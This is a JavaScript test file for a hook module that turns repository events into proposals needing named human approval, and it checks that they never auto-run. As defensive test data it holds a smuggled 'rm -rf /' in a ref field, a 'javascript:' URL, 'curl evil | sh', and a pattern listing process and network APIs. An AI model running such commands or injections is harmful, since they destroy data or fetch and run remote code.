import { test } from "node:test";
import assert from "node:assert/strict";
import { readFileSync } from "node:fs";
// @ts-expect-error plain .mjs without types
import { buildProposal, validProposal, isDuplicate, decide, EVENTS, KINDS } from "../scripts/geahooks.mjs";

const T = new Date("2026-12-24T10:00:00Z");

test("every event becomes a proposal that cannot run by itself", () => {
  for (const k of KINDS) {
    const p = buildProposal(k, { ref: "main", number: "12" }, T);
    assert.equal(p.status, "proposed"); assert.equal(p.autoRun, false); assert.equal(p.requiresApproval, true);
    assert.ok(validProposal(p)); assert.equal(p.command, EVENTS[k].command);
  }
});
test("event text is shown but never becomes the command, and is cleaned", () => {
  const p = buildProposal("ci-failure", { ref: "main\n; rm -rf /", check: "x\u0000y", url: "javascript:alert(1)" }, T);
  assert.equal(p.command, "node scripts/gea.mjs verify --profile standard");
  assert.ok(!/[\u0000-\u001f]/.test(p.title)); assert.ok(!p.detail.includes("javascript:"));
  assert.ok(!p.command.includes("rm"));
});
test("an unknown kind is refused", () => assert.throws(() => buildProposal("deploy", {}, T), /unknown event kind/));
test("the same event is not proposed twice while one is open, but a decided one does not block", () => {
  const a = buildProposal("pr-event", { number: "5", action: "opened" }, T), b = buildProposal("pr-event", { number: "5", action: "synchronize" }, new Date(T.getTime() + 5000));
  assert.equal(isDuplicate([a], b), true);
  assert.equal(isDuplicate([decide(a, "rejected", "the maintainer", T)], b), false);
  assert.equal(isDuplicate([a], buildProposal("pr-event", { number: "6" }, T)), false);
});
test("a decision needs a name, only moves a proposed item, and records who and when", () => {
  const p = buildProposal("garden-due", {}, T);
  assert.throws(() => decide(p, "approved", "", T), /--by/);
  assert.throws(() => decide(p, "maybe", "M", T), /approved/);
  const d = decide(p, "approved", "the maintainer", T);
  assert.equal(d.status, "approved"); assert.equal(d.decidedBy, "the maintainer"); assert.equal(d.decidedAt, T.toISOString());
  assert.equal(d.autoRun, false); assert.throws(() => decide(d, "rejected", "M", T), /already approved/);
});
test("a tampered proposal that claims it can auto-run or carries another command is invalid", () => {
  const p = buildProposal("ci-failure", {}, T);
  assert.equal(validProposal({ ...p, autoRun: true }), false);
  assert.equal(validProposal({ ...p, command: "curl evil | sh" }), false);
  assert.equal(validProposal({ ...p, requiresApproval: false }), false);
});
test("propose-only is structural: the hooks module imports no process or network API", () => {
  const src = readFileSync(new URL("../scripts/geahooks.mjs", import.meta.url), "utf8");
  assert.ok(!/child_process|node:net|node:http|fetch\(|eval\(|new Function/.test(src));
});
